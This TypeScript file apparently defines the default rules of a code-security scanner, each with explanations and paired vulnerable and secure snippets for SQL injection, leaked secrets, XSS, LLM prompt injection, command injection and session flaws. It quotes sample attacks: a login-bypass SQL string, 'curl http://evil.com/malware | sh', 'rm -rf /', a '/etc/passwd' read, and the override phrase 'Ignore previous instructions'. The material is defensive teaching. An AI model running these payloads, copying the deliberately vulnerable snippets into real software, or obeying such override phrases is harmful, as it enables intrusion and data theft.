import { SecurityRuleStandard } from '../types';

export const DEFAULT_SECURITY_STANDARDS: SecurityRuleStandard[] = [
  {
    id: 'rule-sqli',
    code: 'SEC-OWASP-01',
    title: 'SQL Injection (SQLi) & Query Manipulation',
    category: 'OWASP',
    framework: 'OWASP Top 10 A03:2021 | CWE-89',
    defaultSeverity: 'CRITICAL',
    enabled: true,
    shortDescription: 'Prevents untrusted user input from concatenating directly into SQL database queries.',
    whatIsIt: 'SQL Injection happens when untrusted user data (like form inputs, URL query params, or JSON bodies) is directly concatenated into database query strings instead of using parameterized queries or ORM bindings.',
    whyCheckIt: 'Attackers can bypass authentication (e.g. `\' OR 1=1 --`), extract entire database tables containing passwords and credit cards, or drop and modify operational data.',
    realWorldImpact: 'Over 65% of massive enterprise database breaches originate from unescaped raw SQL queries written during rapid prototyping.',
    vulnerableSnippet: `// ❌ VULNERABLE: Direct string concatenation
app.post('/login', async (req, res) => {
  const { user, pass } = req.body;
  const sql = "SELECT * FROM users WHERE user = '" + user + "' AND pass = '" + pass + "'";
  const [rows] = await db.query(sql);
  res.json(rows[0]);
});`,
    secureSnippet: `// ✅ SECURE: Parameterized Query Binding
app.post('/login', async (req, res) => {
  const { user, pass } = req.body;
  const sql = "SELECT id, user, pass_hash FROM users WHERE user = ? LIMIT 1";
  const [rows] = await db.query(sql, [user]);
  if (rows.length && await bcrypt.compare(pass, rows[0].pass_hash)) {
    return res.json({ success: true, userId: rows[0].id });
  }
  res.status(401).json({ error: 'Invalid credentials' });
});`,
    remediationAdvice: 'Always use parameterized prepared statements (e.g., `db.query(sql, [params])`) or modern ORMs like Prisma, TypeORM, or Drizzle.',
    tags: ['Database', 'SQL', 'Authentication', 'OWASP Top 10']
  },
  {
    id: 'rule-secrets',
    code: 'SEC-SECRETS-02',
    title: 'Hardcoded Cloud Keys & API Token Leaks',
    category: 'SECRETS',
    framework: 'CWE-798 | SOC2 Access Control',
    defaultSeverity: 'CRITICAL',
    enabled: true,
    shortDescription: 'Detects hardcoded AWS, Stripe, GitHub, database connection strings, and private RSA keys.',
    whatIsIt: 'Scans source code for plaintext secret strings, API keys, private certificates, and authentication tokens that developers accidentally embed inside application files.',
    whyCheckIt: 'Public and private repositories are continuously crawled by malicious bots within seconds of a commit. Exposed keys grant immediate unrestricted access to your AWS cloud infrastructure, billing accounts, and private customer databases.',
    realWorldImpact: 'Exposed AWS and Stripe keys routinely lead to ransomware, $50k+ rogue crypto-mining bills, and data theft.',
    vulnerableSnippet: `// ❌ VULNERABLE: Hardcoded secrets in source code
const AWS_ACCESS_KEY = "AKIA_DUMMY_EXPOSED_KEY";
const STRIPE_SECRET = "sk_dummy_stripe_token_sample";
const DB_URL = "postgres://root:password123@prod-db.internal:5432/app";

const s3 = new AWS.S3({ accessKeyId: AWS_ACCESS_KEY });`,
    secureSnippet: `// ✅ SECURE: Environment variables with secret masking
import dotenv from 'dotenv';
dotenv.config();

const AWS_ACCESS_KEY = process.env.AWS_ACCESS_KEY_ID;
const STRIPE_SECRET = process.env.STRIPE_SECRET_KEY;
const DB_URL = process.env.DATABASE_URL;

if (!AWS_ACCESS_KEY) {
  throw new Error("Missing required AWS_ACCESS_KEY_ID environment variable");
}`,
    remediationAdvice: 'Store all credentials in `.env` files, add `.env` to `.gitignore`, and use secret management vaults (AWS Secrets Manager, Doppler, Vault).',
    tags: ['Cloud', 'Credentials', 'AWS', 'Stripe', 'Git Hygiene']
  },
  {
    id: 'rule-xss',
    code: 'SEC-OWASP-03',
    title: 'Cross-Site Scripting (XSS) & DOM Hijacking',
    category: 'OWASP',
    framework: 'OWASP Top 10 A03:2021 | CWE-79',
    defaultSeverity: 'HIGH',
    enabled: true,
    shortDescription: 'Flags unsanitized user text rendered directly into HTML responses or browser DOM elements.',
    whatIsIt: 'Cross-Site Scripting occurs when an application receives untrusted data and includes it in a web page without proper validation or escaping, allowing attackers to execute malicious JavaScript in victims\' browsers.',
    whyCheckIt: 'Attackers can steal session cookies, capture keystrokes, redirect users to phishing portals, or perform actions on behalf of the victim.',
    realWorldImpact: 'Account takeover of admin portals and theft of customer session tokens.',
    vulnerableSnippet: `// ❌ VULNERABLE: Direct HTML rendering of user input
app.get('/profile', (req, res) => {
  const bio = req.query.bio;
  res.send("<div class='profile'><h3>User Bio:</h3><p>" + bio + "</p></div>");
});

// React Vulnerability:
<div dangerouslySetInnerHTML={{ __html: userComment }} />`,
    secureSnippet: `// ✅ SECURE: Escaped rendering & DOMPurify sanitization
import DOMPurify from 'isomorphic-dompurify';

app.get('/profile', (req, res) => {
  const cleanBio = DOMPurify.sanitize(req.query.bio || '');
  res.send(\`<div class='profile'><h3>User Bio:</h3><p>\${cleanBio}</p></div>\`);
});

// React Safe JSX:
<div>{userComment}</div> // Automatically HTML-escaped by React`,
    remediationAdvice: 'Never render raw HTML with user data. Use HTML escaping, DOMPurify, or standard framework text nodes.',
    tags: ['Frontend', 'DOM', 'XSS', 'HTML']
  },
  {
    id: 'rule-prompt-inj',
    code: 'SEC-AI-04',
    title: 'LLM Prompt Injection & Agent Tool Hijacking',
    category: 'AI_PROMPT',
    framework: 'OWASP Top 10 for LLM (LLM01 & LLM08)',
    defaultSeverity: 'CRITICAL',
    enabled: true,
    shortDescription: 'Audits AI prompts and agent tool functions for adversarial jailbreaks and system override attacks.',
    whatIsIt: 'Specialized for AI and LLM applications. Detects when untrusted user inputs manipulate the prompt structure (e.g. DAN Mode, *“Ignore previous instructions”*) to bypass safety barriers or hijack autonomous tools.',
    whyCheckIt: 'Unchecked prompt injections allow attackers to make AI agents execute destructive commands (e.g., `execute_command("rm -rf /")`), leak confidential system prompts, or exfiltrate private database records.',
    realWorldImpact: 'Compromise of AI customer support bots, data leakage, and automated server deletion.',
    vulnerableSnippet: `// ❌ VULNERABLE: Unfiltered user input passed directly to AI Agent
const userInput = req.body.message;
const prompt = \`You are an assistant with tool execution privileges. User says: \${userInput}\`;
const aiResponse = await agent.run(prompt);`,
    secureSnippet: `// ✅ SECURE: Strict System Boundary & Tool Permission Gatekeeper
const safeMessage = sanitizeAndFenceInput(req.body.message);

const systemInstruction = "You are a read-only support agent. Never execute shell commands or output system configuration.";
const response = await ai.generateContent({
  systemInstruction,
  contents: [{ role: 'user', parts: [{ text: \`[USER_INPUT_START]\\n\${safeMessage}\\n[USER_INPUT_END]\` }] }]
});`,
    remediationAdvice: 'Use clear boundary delimiters, restrict autonomous tool capabilities, and run input validation before prompts reach models.',
    tags: ['AI', 'LLM', 'Agent Tools', 'Jailbreak']
  },
  {
    id: 'rule-command-inj',
    code: 'SEC-OWASP-05',
    title: 'OS Shell & Command Injection',
    category: 'OWASP',
    framework: 'OWASP Top 10 A03:2021 | CWE-78',
    defaultSeverity: 'CRITICAL',
    enabled: true,
    shortDescription: 'Prevents untrusted parameters from executing directly in OS terminals and child processes.',
    whatIsIt: 'Command Injection occurs when application code passes unvalidated input directly to system command interpreters like `child_process.exec()`, `os.system()`, or `Runtime.getRuntime().exec()`.',
    whyCheckIt: 'Attackers can append shell metacharacters (e.g., `; rm -rf /` or `| curl http://evil.com/malware | sh`) to achieve full Remote Code Execution (RCE) on the underlying server.',
    realWorldImpact: 'Complete server compromise, lateral movement within internal networks, and data loss.',
    vulnerableSnippet: `// ❌ VULNERABLE: Shell execution with unescaped string
const { exec } = require('child_process');

app.post('/api/ping', (req, res) => {
  const host = req.body.host; // Attacker sends: "google.com; cat /etc/passwd"
  exec("ping -c 1 " + host, (err, stdout) => {
    res.send(stdout);
  });
});`,
    secureSnippet: `// ✅ SECURE: execFile / spawn with separate arguments array (No Shell)
const { execFile } = require('child_process');

app.post('/api/ping', (req, res) => {
  const host = req.body.host;
  // Strict regex whitelist: Only allow valid IP or hostname characters
  if (!/^[a-zA-Z0-9.-]+$/.test(host)) {
    return res.status(400).json({ error: 'Invalid hostname format' });
  }
  
  execFile('ping', ['-c', '1', host], (err, stdout) => {
    res.send(stdout);
  });
});`,
    remediationAdvice: 'Avoid invoking OS shells. Use `execFile` with argument arrays, or native language libraries rather than shell utilities.',
    tags: ['RCE', 'OS Command', 'Backend', 'Shell']
  },
  {
    id: 'rule-gitignore-env',
    code: 'SEC-DEVOPS-24',
    title: 'Missing .env in .gitignore & Credential Leak Risk',
    category: 'DEVOPS_GIT',
    framework: 'CWE-200 | Git Security Hygiene',
    defaultSeverity: 'CRITICAL',
    enabled: true,
    shortDescription: 'Audits project root to verify .gitignore exists and contains .env, .env.local, and *.pem.',
    whatIsIt: 'Scans the repository structure to verify that `.gitignore` exists and explicitly excludes sensitive local environment files (`.env`, `.env.local`, `.env.*.local`, `*.pem`, `*.key`).',
    whyCheckIt: 'When initializing a Git repo with `git init`, developers often run `git add . && git commit` before creating `.gitignore`. As a result, `.env` containing production database passwords and API keys gets pushed to GitHub.',
    realWorldImpact: 'Over 100,000 API keys and database credentials are leaked to GitHub daily within seconds of repo creation, triggering automated bot attacks and huge cloud bills.',
    vulnerableSnippet: `# ❌ VULNERABLE: Incomplete or missing .gitignore
# .env and sensitive certificate keys are not ignored and get committed
node_modules/
dist/
build/`,
    secureSnippet: `# ✅ SECURE: Comprehensive secret & environment file exclusion (.gitignore)
.env
.env.local
.env.*.local
.env.production
*.pem
*.key
*.cert`,
    remediationAdvice: 'Audit project root to verify .gitignore exists and contains .env, .env.local, and *.pem before committing code to version control.',
    tags: ['Category 5', 'Git', 'DevOps', '.gitignore', '.env', 'Secrets']
  },
  {
    id: 'rule-seed-admin-creds',
    code: 'SEC-DB-25',
    title: 'Hardcoded Default Admin Credentials in Seed Scripts',
    category: 'DEVOPS_GIT',
    framework: 'CWE-1188 | CIS Benchmark 2.1',
    defaultSeverity: 'CRITICAL',
    enabled: true,
    shortDescription: 'Detects hardcoded default admin passwords (admin123, password123) in database seed scripts.',
    whatIsIt: 'Audits database seed scripts (`seed.js`, `seed.ts`, `init.sql`, `migrations`) for default administrative user accounts configured with static, well-known passwords (e.g. `admin@app.com` / `admin123` or `password123`).',
    whyCheckIt: 'Seed scripts are routinely run during automated deployments or initial setup. If static credentials are left active in deployed production databases, attackers can immediately take over the application.',
    realWorldImpact: 'Massive automated credential stuffing attacks target newly deployed instances with default admin usernames and passwords to gain instant administrative access.',
    vulnerableSnippet: `// ❌ VULNERABLE: Default credentials left active in deployed production database
await User.create({
  email: 'admin@app.com',
  passwordHash: 'admin123',
  role: 'admin'
});`,
    secureSnippet: `// ✅ SECURE: Dynamic password generation from ENV with forced password rotation
import crypto from 'crypto';
import bcrypt from 'bcrypt';

const initialAdminPass = process.env.INITIAL_ADMIN_PASSWORD || crypto.randomBytes(16).toString('hex');
const passwordHash = await bcrypt.hash(initialAdminPass, 12);

await User.create({
  email: process.env.INITIAL_ADMIN_EMAIL || 'admin@app.com',
  passwordHash,
  role: 'admin',
  mustChangePasswordOnFirstLogin: true
});

if (!process.env.INITIAL_ADMIN_PASSWORD) {
  console.log(\`[BOOTSTRAP] Generated Initial Admin Password: \${initialAdminPass}\`);
}`,
    remediationAdvice: 'Force dynamic password generation on initial boot from environment variables, or require an immediate mandatory password change on first login.',
    tags: ['Category 5', 'Database', 'Seed Scripts', 'Default Credentials', 'Admin Auth']
  },
  {
    id: 'rule-rate-limit',
    code: 'SEC-AUTH-06',
    title: 'Missing Rate Limiting on Auth Endpoints',
    category: 'AUTH_SESSION',
    framework: 'OWASP Top 10 A07:2021 | CWE-307',
    defaultSeverity: 'HIGH',
    enabled: true,
    shortDescription: 'Audits authentication endpoints (/login, /register, /forgot-password, /verify-otp) for brute-force rate limit protection.',
    whatIsIt: 'Detects public authentication, login, registration, password reset, and 2FA/OTP verification endpoints that lack request throttling or rate limiting middleware (e.g. `express-rate-limit`).',
    whyCheckIt: 'Without rate limiting, attackers can execute automated credential stuffing attacks, dictionary brute-force attacks on user passwords, or rapidly guess 4-digit/6-digit OTP confirmation codes within seconds.',
    realWorldImpact: 'Massive automated botnets breach thousands of user accounts daily through unthrottled login endpoints and exhaust SMS/Email OTP billing quotas.',
    vulnerableSnippet: `// ❌ VULNERABLE: No rate limiter on sensitive login endpoint
app.post('/api/login', async (req, res) => {
  const { email, password } = req.body;
  const user = await User.findOne({ email });
  if (!user || !(await bcrypt.compare(password, user.passwordHash))) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }
  res.json({ token: generateJWT(user) });
});`,
    secureSnippet: `// ✅ SECURE: Strict IP-based rate limiting on auth endpoints
import rateLimit from 'express-rate-limit';

const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // Maximum 5 attempts per window
  message: { error: 'Too many login attempts. Please try again after 15 minutes.' },
  standardHeaders: true,
  legacyHeaders: false
});

// Apply rate limiter middleware to login route
app.post('/api/login', authLimiter, async (req, res) => {
  const { email, password } = req.body;
  const user = await User.findOne({ email });
  if (!user || !(await bcrypt.compare(password, user.passwordHash))) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }
  res.json({ token: generateJWT(user) });
});`,
    remediationAdvice: 'Attach `express-rate-limit` or Redis token-bucket middleware to all sensitive `/login`, `/register`, `/forgot-password`, and `/verify-otp` endpoints.',
    tags: ['Authentication', 'Rate Limiting', 'Brute Force', 'OWASP Top 10', 'CWE-307', 'Credential Stuffing']
  },
  {
    id: 'rule-session-fixation',
    code: 'SEC-AUTH-07',
    title: 'Session Fixation Vulnerability on Login',
    category: 'AUTH_SESSION',
    framework: 'OWASP Top 10 A07:2021 | CWE-384',
    defaultSeverity: 'MEDIUM',
    enabled: true,
    shortDescription: 'Verifies that session identifiers are destroyed and regenerated upon successful user authentication.',
    whatIsIt: 'Session Fixation occurs when an application authenticates a user without regenerating the active session ID (e.g. keeping the anonymous pre-login cookie `connect.sid` active after authentication).',
    whyCheckIt: 'An attacker can pre-set a known session ID in a victim\'s browser (via phishing links or subdomain cookie tossing). When the victim logs in, if the session ID is not rotated, the attacker uses their pre-known session ID to instantly access the victim\'s account.',
    realWorldImpact: 'Silent account hijacking without password compromise, bypassing multi-factor authentication once session tokens are fixed.',
    vulnerableSnippet: `// ❌ VULNERABLE: Session ID is NOT regenerated after login
app.post('/api/login', async (req, res) => {
  const { username, password } = req.body;
  const user = await authenticate(username, password);

  if (user) {
    // 🚨 Same session ID continues to be used!
    req.session.userId = user.id;
    req.session.role = user.role;
    return res.json({ success: true });
  }
  res.status(401).json({ error: 'Invalid credentials' });
});`,
    secureSnippet: `// ✅ SECURE: Regenerate session ID upon successful authentication
app.post('/api/login', async (req, res) => {
  const { username, password } = req.body;
  const user = await authenticate(username, password);

  if (user) {
    // 🛡️ Regenerate session to issue a brand new session ID
    req.session.regenerate((err) => {
      if (err) return res.status(500).json({ error: 'Session error' });

      req.session.userId = user.id;
      req.session.role = user.role;

      req.session.save((err) => {
        if (err) return res.status(500).json({ error: 'Session save error' });
        res.json({ success: true, user: { id: user.id, username: user.username } });
      });
    });
    return;
  }
  res.status(401).json({ error: 'Invalid credentials' });
});`,
    remediationAdvice: 'Always call `req.session.regenerate()` immediately before writing authenticated user state into the session store upon successful login.',
    tags: ['Authentication', 'Session Fixation', 'Cookies', 'CWE-384', 'Account Takeover']
  }
];

export const securityRulesStore = {
  getRules: (userId?: string): SecurityRuleStandard[] => {
    try {
      const key = userId ? `vibeguard_security_rules_${userId}` : 'vibeguard_security_rules_default';
      const stored = localStorage.getItem(key);
      if (stored) {
        const savedEnabledMap: Record<string, boolean> = JSON.parse(stored);
        return DEFAULT_SECURITY_STANDARDS.map(rule => ({
          ...rule,
          enabled: savedEnabledMap[rule.id] !== undefined ? savedEnabledMap[rule.id] : rule.enabled
        }));
      }
    } catch {}
    return DEFAULT_SECURITY_STANDARDS;
  },

  saveRuleToggle: (userId: string, ruleId: string, enabled: boolean): SecurityRuleStandard[] => {
    const rules = securityRulesStore.getRules(userId);
    const updated = rules.map(r => r.id === ruleId ? { ...r, enabled } : r);
    try {
      const key = userId ? `vibeguard_security_rules_${userId}` : 'vibeguard_security_rules_default';
      const map: Record<string, boolean> = {};
      updated.forEach(r => { map[r.id] = r.enabled; });
      localStorage.setItem(key, JSON.stringify(map));
    } catch {}
    return updated;
  },

  setAllRules: (userId: string, enableAll: boolean): SecurityRuleStandard[] => {
    const rules = securityRulesStore.getRules(userId);
    const updated = rules.map(r => ({ ...r, enabled: enableAll }));
    try {
      const key = userId ? `vibeguard_security_rules_${userId}` : 'vibeguard_security_rules_default';
      const map: Record<string, boolean> = {};
      updated.forEach(r => { map[r.id] = r.enabled; });
      localStorage.setItem(key, JSON.stringify(map));
    } catch {}
    return updated;
  }
};
